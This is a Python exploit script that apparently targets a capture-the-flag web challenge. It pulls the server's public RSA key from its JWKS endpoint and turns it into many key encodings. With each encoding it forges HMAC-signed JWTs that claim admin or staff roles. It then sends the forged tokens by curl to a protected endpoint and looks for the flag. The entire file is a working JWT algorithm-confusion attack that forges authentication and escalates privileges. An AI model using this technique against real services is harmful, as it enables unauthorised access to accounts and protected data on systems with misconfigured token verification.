#!/usr/bin/env python3
"""More HS256 confusion key encodings."""
import base64, json, hmac, hashlib, subprocess, sys, urllib.request

def b64url(d):
    if isinstance(d, dict): d = json.dumps(d, separators=(',',':')).encode()
    if isinstance(d, str): d = d.encode()
    return base64.urlsafe_b64encode(d).rstrip(b'=').decode()

URL = sys.argv[1] if len(sys.argv) > 1 else 'https://paper-trail-d6fc0e93998cc49e.tjc.tf'
jwks = json.loads(urllib.request.urlopen(f'{URL}/.well-known/jwks.json').read())
k = jwks['keys'][0]
n_int = int.from_bytes(base64.urlsafe_b64decode(k['n']+'=='), 'big')
e_int = int.from_bytes(base64.urlsafe_b64decode(k['e']+'=='), 'big')
print(f'n bits: {n_int.bit_length()}, e={e_int}')

n_bytes = n_int.to_bytes(256, 'big')
n_b64u = base64.urlsafe_b64encode(n_bytes).rstrip(b'=')
n_b64 = base64.b64encode(n_bytes)

from cryptography.hazmat.primitives.asymmetric import rsa, padding
from cryptography.hazmat.primitives import hashes, serialization

pubkey = rsa.RSAPublicNumbers(e_int, n_int).public_key()
pem_pkcs1 = pubkey.public_bytes(serialization.Encoding.PEM, serialization.PublicFormat.PKCS1)
pem_spki = pubkey.public_bytes(serialization.Encoding.PEM, serialization.PublicFormat.SubjectPublicKeyInfo)
der_pkcs1 = pubkey.public_bytes(serialization.Encoding.DER, serialization.PublicFormat.PKCS1)
der_spki = pubkey.public_bytes(serialization.Encoding.DER, serialization.PublicFormat.SubjectPublicKeyInfo)

# All candidate keys
candidates = [
    ('pem_pkcs1', pem_pkcs1),
    ('pem_pkcs1_no_newline', pem_pkcs1.rstrip(b'\n')),
    ('pem_pkcs1_strip', pem_pkcs1.strip()),
    ('pem_spki', pem_spki),
    ('pem_spki_strip', pem_spki.strip()),
    ('pem_spki_no_newline', pem_spki.rstrip(b'\n')),
    ('der_pkcs1', der_pkcs1),
    ('der_spki', der_spki),
    ('n_bytes', n_bytes),
    ('n_b64u', n_b64u),
    ('n_b64', n_b64),
    ('n_hex', n_bytes.hex().encode()),
    ('n_int_str', str(n_int).encode()),
    ('jwk_json', json.dumps(k, separators=(',',':')).encode()),
    ('jwk_n_value', k['n'].encode()),
    ('jwk_kid', k['kid'].encode()),
]

base_payload = {"iss":"paper-trail-office","aud":"paper-trail-visitors",
                "sub":"X","name":"X","role":"admin",
                "iat":1779007434,"nbf":1779007434,"exp":1799999999}

def test(token, label):
    r = subprocess.run(['curl','-sL','-m','8','-w','\n%{http_code}', f'{URL}/drawer','-A','Mozilla/5.0','-b',f'paper_badge={token}'],
                       capture_output=True, text=True, timeout=12)
    body, _, code = r.stdout.rpartition('\n')
    if 'tjctf{' in body: print(f'[{label}] *** FLAG ***\n{body[:2000]}'); return True
    msg = 'REJ' if 'rejected' in body else 'ROLE' if 'stays shut' in body else 'NOBADGE' if 'badge is required' in body else f'NEW({body[:200]})'
    if msg != 'REJ':
        print(f'[{label}] {code} {msg}')
    return False

# Try HS256, HS384, HS512 with all candidates
for alg, hashfn in [('HS256', hashlib.sha256), ('HS384', hashlib.sha384), ('HS512', hashlib.sha512)]:
    for role in ['admin','staff','vault-keeper']:
        for cname, ckey in candidates:
            h = {'alg':alg,'typ':'JWT','kid':'front-desk-2026'}
            p = dict(base_payload); p['role'] = role
            h_b64 = b64url(h); p_b64 = b64url(p)
            sig = hmac.new(ckey, f'{h_b64}.{p_b64}'.encode(), hashfn).digest()
            sig_b64 = base64.urlsafe_b64encode(sig).rstrip(b'=').decode()
            token = f'{h_b64}.{p_b64}.{sig_b64}'
            if test(token, f'{alg}/{role}/{cname}'):
                sys.exit(0)
print('done')
